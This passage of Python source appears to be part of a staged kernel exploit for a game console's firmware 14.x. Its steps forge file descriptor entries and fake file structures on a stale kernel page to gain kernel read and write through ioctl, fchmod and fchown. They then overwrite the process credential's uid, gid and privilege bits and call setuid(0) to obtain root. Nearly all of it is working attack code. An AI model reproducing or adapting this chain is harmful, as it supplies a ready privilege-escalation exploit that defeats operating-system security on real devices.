            for x in list(info['miss']) + list(info.get('zero', [])):
                for c in marks:
                    t = 8 + ENTRY * c - x
                    if t >= 0 and t % KPAGE == 0:
                        p = t // KPAGE
                        say('stale page %4d is table page %d: marker %d lies at +%#x (first entry at +%s, %d entries, common file %s x%d)' % (
                            info['p'], p, c, x - 8, '-' if info['first'] < 0 else '%#x' % (info['first'] - 8), info['n'], info['rep'], info['repn']))
                        maps.setdefault(p, []).append(dict(stale=info['p'], mark=c, x=x, rep=info['rep']))
        if not maps:
            raise SystemExit('no live table page among the table-like pages (all retired, or the live one is elsewhere)')
        chosen = None
        for p in sorted(maps):
            for m in maps[p]:
                x = m['x'] - 8                                    # the marker's entry offset on its page
                if x + 40 + NSLOT * ENTRY <= KPAGE and m['mark'] + NSLOT < last:
                    chosen = (p, m['mark'] + 1, x + ENTRY, m)     # the block right after the marker
                    break
                if x - NSLOT * ENTRY >= 0 and m['mark'] - NSLOT >= 0:
                    chosen = (p, m['mark'] - NSLOT, x - NSLOT * ENTRY, m)   # or right before it
                    break
            if chosen:
                break
        if not chosen:
            raise SystemExit('no room for the block in a live table page')
        p, b0, o, m = chosen
        assert o == ENTRY * b0 - p * KPAGE and 0 <= o and o + NSLOT * ENTRY <= KPAGE
        st['block'] = dict(k=p, b0=b0, off=o, stale=m['stale'], rep=m['rep'], unused=False)
        save(st)
        say('the block: descriptors %d..%d = table page %d + %#x (stale page %d)' % (b0, b0 + NSLOT - 1, p, o, m['stale']))
    elif step == 'stack':
        sp = int(sys.argv[2], 0) if len(sys.argv) > 2 else st['stack_pages'][0]
        d = L.peek(sp, 0, 0x4000)
        open('/tmp/v19/work/console/fd13-%s-stack%d.bin' % (L.STAMP, sp), 'wb').write(d)
        base = stack_base(d, st['wrap'])
        st['stack'] = dict(stale=sp, base=base)
        say('the stack page %d is at %#x; the forged files go to %#x' % (sp, base, base + 0x1000))
    elif step == 'block':
        b = st['block']
        if b.get('unused'):
            say('the block lies in descriptors that were never opened: nothing to close')
        else:
            r, _ = L.call([(CLOSE, [fd], None) for fd in range(b['b0'], b['b0'] + NSLOT)], 'close the block of %d descriptors' % NSLOT)
            say('closed: %d of %d answered 0' % (sum(1 for x in r if x == 0), NSLOT))
        fops = (SHMOPS_14_00 + st['slide']) & 0xffffffffffffffff
        st['fops'] = fops
        base = st['stack']['base']
        L.poke(st['stack']['stale'], 0x2000, b'\x44\x43\x42\x41' * 64)          # a marker the forged files will be asked for
        files = b''.join(fake((base + 0x2000 + 4 * i - 0xbc) & 0xffffffffffffffff, fops) for i in range(NSLOT))
        L.poke(st['stack']['stale'], 0x1000, files)
        L.poke(b['stale'], b['off'], b''.join(entry(base + 0x1000 + 0x40 * i) for i in range(NSLOT)))
        v = L.js(JS_GETFL % ', '.join(str(b['b0'] + i) for i in range(NSLOT)), 'F_GETFL on the block', 60.0)
        say('F_GETFL: %s' % json.dumps(v)[:400])
        vals = set(str(x) for x in v) if isinstance(v, list) else None
        st['getfl'] = sorted(vals)[:6] if vals else None
        say('the forged flags: %s' % [hex(int(x)) for x in vals] if vals else None)
        good = bool(vals) and len(vals) == 1 and (int(v[0]) & 0xffff) == (FLAGS & 0xffff) and (int(v[0]) >> 24) == (FLAGS >> 24)
        if not good:
            raise SystemExit('F_GETFL did not return the forged flags on every descriptor of the block: nothing more is done')
        st['forged'] = True
        save(st)
        say('THE ENTRY IS FORGED AND SEEN (F_GETFL gave the forged flags on every descriptor of the block); the call through the file operations is the step `probe`.')
    elif step == 'probe':
        # the first call through the forged file's operations: the ioctl of 14.00's shared memory (the dword at f_data+0xbc) on
        # ONE descriptor; when it gives the marker, all NSLOT are asked. The operations table's address is 14.00's plus the
        # base shift — if that is wrong on 14.10 this call takes the console down.
        b = st['block']
        assert st.get('forged'), 'the entry was not proved (step block)'
        v = L.js(JS_KREAD % (b['b0'], 1, SHM_IOCTL_4), 'ONE forged file asked for the marker', 60.0)
        say('one forged file: %s' % json.dumps(v)[:300])
        if not (isinstance(v, dict) and v.get('bad') == [] and (v['v'][0] & 0xffffffff) == 0x41424344):
            raise SystemExit('the one read did not give the marker: nothing more is done')
        v = L.js(JS_KREAD % (b['b0'], NSLOT, SHM_IOCTL_4), 'the forged files asked for the marker', 60.0)
        say('the ioctl through the forged files: %s' % json.dumps(v)[:700])
        if not (isinstance(v, dict) and v.get('bad') == [] and all((x & 0xffffffff) == 0x41424344 for x in v['v'])):
            raise SystemExit('the read through the forged files did not give the marker: nothing more is done')
        say('KERNEL READ through the forged files: WORKS')
    elif step == 'kread':
        a = int(sys.argv[2], 0)
        n = int(sys.argv[3], 0) if len(sys.argv) > 3 else 8
        assert 1 <= n <= NSLOT
        v = readat(st, a, n)
        say('dwords at %#x: %s' % (a, ' '.join('%08x' % (x & 0xffffffff) for x in v)))
    elif step == 'wtest':
        """which writes 14.10 accepts, on the parked thread's stack page (harmless area): (a) fchmod of 0x1ab; (b) fchown with both
        values new; (c) fchown with the first value kept; (d) fchown with the first value = our uid and the second kept"""
        b = st['block']
        base = st['stack']['base']
        sp = st['stack']['stale']
        ids, _ = L.call([(GETUID, [], None), (GETGID, [], None)], 'getuid getgid')
        uid, gid = ids[0], ids[1]
        L.poke(sp, 0x2000, b'\x00' * 0x100)
        L.poke(sp, 0x2060, struct.pack('<2I', 0x11111111, 0))
        L.poke(sp, 0x2080, struct.pack('<2I', 0x33333333, 0x44444444))
        files = {59: fake((base + 0x2020 - 0xbc) & 0xffffffffffffffff, st['fops']), 60: fake((base + 0x2000 - 0xbc) & 0xffffffffffffffff, st['fops']),
                 61: fake((base + 0x2040 - 0x14) & 0xffffffffffffffff, st['fops']), 62: fake((base + 0x2060 - 0x14) & 0xffffffffffffffff, st['fops']),
                 63: fake((base + 0x2080 - 0x14) & 0xffffffffffffffff, st['fops'])}
        for slot, f in files.items():
            L.poke(sp, 0x1000 + 0x40 * slot, f)
        t0, b0 = b['b0'], b['b0']
        v = L.js(js_kwrite([(t0 + 59, FCHMOD, [t0 + 59, 0x1fab, 0, 0, 0, 0]), (t0 + 60, FCHMOD, [t0 + 60, 0x1ab, 0, 0, 0, 0]), (t0 + 61, FCHOWN, [t0 + 61, 0x11223344, 0x55667788, 0, 0, 0]),
                            (t0 + 62, FCHOWN, [t0 + 62, 0x11111111, 0x22222222, 0, 0, 0]), (t0 + 63, FCHOWN, [t0 + 63, uid, 0x44444444, 0, 0, 0])]),
                 'four write forms on the stack page', 60.0)
        say('fchmod(0x1fab) → %s;   fchmod(0x1ab) → %s;   fchown(0x11223344, 0x55667788) → %s;   fchown(kept 0x11111111, 0x22222222) → %s;   fchown(uid %d, kept 0x44444444) → %s' % (
            v[0][2], v[1][2], v[2][2], v[3][2], uid, v[4][2]))
        L.poke(sp, 0x1000 + 0x40 * 59, fake((base + 0x2020 - 0xbc) & 0xffffffffffffffff, st['fops']))
        L.poke(sp, 0x1000 + 0x40 * 60, fake((base + 0x2000 - 0xbc) & 0xffffffffffffffff, st['fops']))
        L.poke(sp, 0x1000 + 0x40 * 61, fake((base + 0x2040 - 0xbc) & 0xffffffffffffffff, st['fops']))
        L.poke(sp, 0x1000 + 0x40 * 62, fake((base + 0x2060 - 0xbc) & 0xffffffffffffffff, st['fops']))
        L.poke(sp, 0x1000 + 0x40 * 63, fake((base + 0x2080 - 0xbc) & 0xffffffffffffffff, st['fops']))
        v = L.js(JS_KREAD % (t0 + 59, 5, SHM_IOCTL_4), 'read the five dwords back', 60.0)
        w = [x & 0xffffffff for x in v['v']] if isinstance(v, dict) and 'v' in v else []
        say('after: +0x2020 %08x (zero before; fchmod 0x1fab); +0x2000 %08x (zero before; fchmod 0x1ab); +0x2040 %08x (zero); +0x2060 %08x (11111111); +0x2080 %08x (33333333)' % tuple(w + [0] * (5 - len(w))))
        st['wtest'] = dict(calls=v, words=w)
        if len(w) == 5:
            say('   fchmod keeps twelve bits: %s; keeps sixteen: %s;   fchown with both new: %s;   with the first kept: %s;   with our uid: %s' % (
                'YES' if w[1] == 0x1ab else 'no (%08x)' % w[1], 'YES' if w[0] == 0x1fab else 'no (%08x)' % w[0],
                'YES' if w[2] == 0x11223344 else 'no', 'YES' if w[3] == 0x22222222 else 'no', 'YES' if w[4] == uid else 'no'))
    elif step == 'kwrite':
        a = int(sys.argv[2], 0)
        w0, w1 = int(sys.argv[3], 0) & 0xffffffff, int(sys.argv[4], 0) & 0xffffffff
        slot = int(sys.argv[5], 0) if len(sys.argv) > 5 else NSLOT - 1
        v = write2(st, a, w0, w1, slot)
        say('fchown → %s' % json.dumps(v)[:300])
    elif step == 'cw':
        """ONE dword of at most 12 bits at a kernel address through fchmod (it writes the mode at f_data+0xbc)"""
        a = int(sys.argv[2], 0)
        val = int(sys.argv[3], 0)
        slot = int(sys.argv[4], 0) if len(sys.argv) > 4 else NSLOT - 3
        assert 0 <= val <= 0xfff
        b = st['block']
        L.poke(st['stack']['stale'], 0x1000 + 0x40 * slot, fake((a - 0xbc) & 0xffffffffffffffff, st['fops']))
        v = L.js(js_kwrite([(b['b0'] + slot, FCHMOD, [b['b0'] + slot, val, 0, 0, 0])]), 'fchmod: %#x at %#x' % (val, a), 60.0)
        st.setdefault('writes', []).append([a, val, 'fchmod', v])
        say('fchmod → %s' % json.dumps(v)[:300])
    elif step == 'credread':
        n = int(sys.argv[2], 0) if len(sys.argv) > 2 else NSLOT
        v = readat(st, st['cred'], n)
        for i in range(0, n, 4):
            say('   cred +%03x: %s' % (4 * i, ' '.join('%08x' % (x & 0xffffffff) for x in v[i:i + 4])))
        st['cred_words'] = v
    elif step == 'rootf':
        """uid, ruid and svuid set to 0 through fchmod, and every word of the credential that holds our gid set to 0 — only where the
        credential AS READ shows our ids there (the offsets of 14.00 are a guide, the read decides)"""
        c, w = st['cred'], st['cred_words']
        r, _ = L.call([(GETUID, [], None), (GETGID, [], None)], 'getuid getgid')
        uid, gid = r[0], r[1]
        if [w[o // 4] for o in (4, 8, 0xc)] != [uid] * 3:
            raise SystemExit('the credential does not show uid %d at +4, +8 and +0xc (it shows %s): NOTHING IS WRITTEN' % (uid, [hex(w[o // 4]) for o in (4, 8, 0xc)]))
        gpos = [4 * i for i in range(NSLOT) if w[i] == gid]
        say('the credential shows uid %d three times (+4, +8, +0xc) and gid %d at %s: all of these go to 0' % (uid, gid, ['+%#x' % x for x in gpos]))
        st['rootf'] = dict(uid=uid, gid=gid, gpos=gpos)
        save(st)
        b = st['block']
        for o in (4, 8, 0xc) + tuple(gpos):
            L.poke(st['stack']['stale'], 0x1000 + 0x40 * (NSLOT - 3), fake((c + o - 0xbc) & 0xffffffffffffffff, st['fops']))
            v = L.js(js_kwrite([(b['b0'] + NSLOT - 3, FCHMOD, [b['b0'] + NSLOT - 3, 0, 0, 0, 0])]), 'fchmod 0 at cred+%#x' % o, 60.0)
            st.setdefault('writes', []).append([c + o, 0, 'fchmod', v])
        r, _ = L.call([(GETUID, [], None), (GETEUID, [], None), (GETGID, [], None), (GETEGID, [], None)], 'getuid geteuid getgid getegid')
        st['root'] = (r[0] == 0 and r[1] == 0)
        say('after the writes: uid %s euid %s gid %s egid %s' % tuple(r))
        v = readat(st, c, NSLOT)
        st['cred_words'] = v
        say('the credential now, +0..+0x20: %s' % ' '.join('%08x' % (x & 0xffffffff) for x in v[:8]))
    elif step == 'patch':
        """the prior art's two writes into the credential (firmware 14.00: bits 61 and 62 of the word at +0x68, bit 7 of the byte
        at +0x82), done only when the credential as read shows three times uid 1 where 14.00 has it"""
        c, w = st['cred'], st['cred_words']
        ids = [w[i] & 0xffffffff for i in (1, 2, 3)]
        now, _ = L.call([(GETUID, [], None)], 'getuid')
        say('the credential as read: +4 %d, +8 %d, +0xc %d (getuid says %d); +0x68 %08x %08x; +0x80 %08x %08x; +0xb0 %08x %08x' % (
            ids[0], ids[1], ids[2], now[0], w[0x68 // 4], w[0x6c // 4], w[0x80 // 4], w[0x84 // 4], w[0xb0 // 4], w[0xb4 // 4]))
        if ids != [now[0]] * 3:
            raise SystemExit('the credential does not show the uid %d at +4, +8 and +0xc: the offsets of 14.00 do not hold — NOTHING IS WRITTEN' % now[0])
        st['patched'] = dict(w68=[w[0x68 // 4], w[0x6c // 4]], w80=[w[0x80 // 4], w[0x84 // 4]])
        save(st)
        write2(st, c + 0x68, w[0x68 // 4], w[0x6c // 4] | 0xe0000000, NSLOT - 2)
        write2(st, c + 0x80, w[0x80 // 4] | 0x80, w[0x84 // 4], NSLOT - 1)
        v = readat(st, c + 0x60, 12)
        say('after the two writes, +0x60..+0x8c: %s' % ' '.join('%08x' % (x & 0xffffffff) for x in v))
        if (v[2], v[3], v[8]) != (w[0x68 // 4], w[0x6c // 4] | 0xe0000000, w[0x80 // 4] | 0x80):
            raise SystemExit('the two words did not change as asked: nothing more is done')
        say('THE CREDENTIAL IS PATCHED — now: setuid(0) (step root0)')
    elif step == 'root0':
        if not st.get('patched'):
            raise SystemExit('the credential was not patched (step patch) — setuid(0) would only refuse')
        r, _ = L.call([(SETUID, [0], 'e'), (GETUID, [], None), (GETEUID, [], None), (GETGID, [], None), (GETEGID, [], None)], 'setuid(0), then the ids')
        st['root'] = (r[0] == 0 and r[1] == 0)
        say('setuid(0): %s; uid %s euid %s gid %s egid %s' % tuple(str(x) for x in r))
    elif step == 'creds':
        b = st['block']
        fp = int(b['rep'], 16)
        say('the copied file\'s own address: %#x' % fp)
        out = {}
        for a, n in ((fp + 0x10, 4), ):
            L.poke(st['stack']['stale'], 0x1000, b''.join(fake((a + 4 * i - 0xbc) & 0xffffffffffffffff, st['fops']) for i in range(NSLOT)))
            v = L.js(JS_KREAD % (b['b0'], n, SHM_IOCTL_4), 'read %d dwords at %#x' % (n, a), 60.0)
            say('dwords at %#x: %s' % (a, ' '.join('%08x' % (x & 0xffffffff) for x in v['v'])))
            out[a] = v['v']
        w = out[fp + 0x10]
        cred = (w[1] << 32) | w[0]
        st['cred'] = cred
        say('the file\'s cred pointer (two dwords at +0x10, +0x14): %#x' % cred)
        v = readat(st, cred, NSLOT)
        for i in range(0, NSLOT, 4):
            say('   cred +%03x: %s' % (4 * i, ' '.join('%08x' % (x & 0xffffffff) for x in v['v'][i:i + 4])))
        st['cred_words'] = v['v']
    elif step == 'ids':
        r, _ = L.call([(GETUID, [], 'e'), (GETEUID, [], 'e'), (GETGID, [], 'e'), (GETEGID, [], 'e')], 'getuid geteuid getgid getegid')
    else:
        say('steps: setup | victim | drain MB | freegrow N [ms] | right | scan | more N | live | stack | block | kread A N | wtest | kwrite A V0 V1 | cw A V | creds | credread N | rootf | patch | root0 | ids | q')
    save(st)
    L.alive(step or 'ping')


if __name__ == '__main__':
    main()
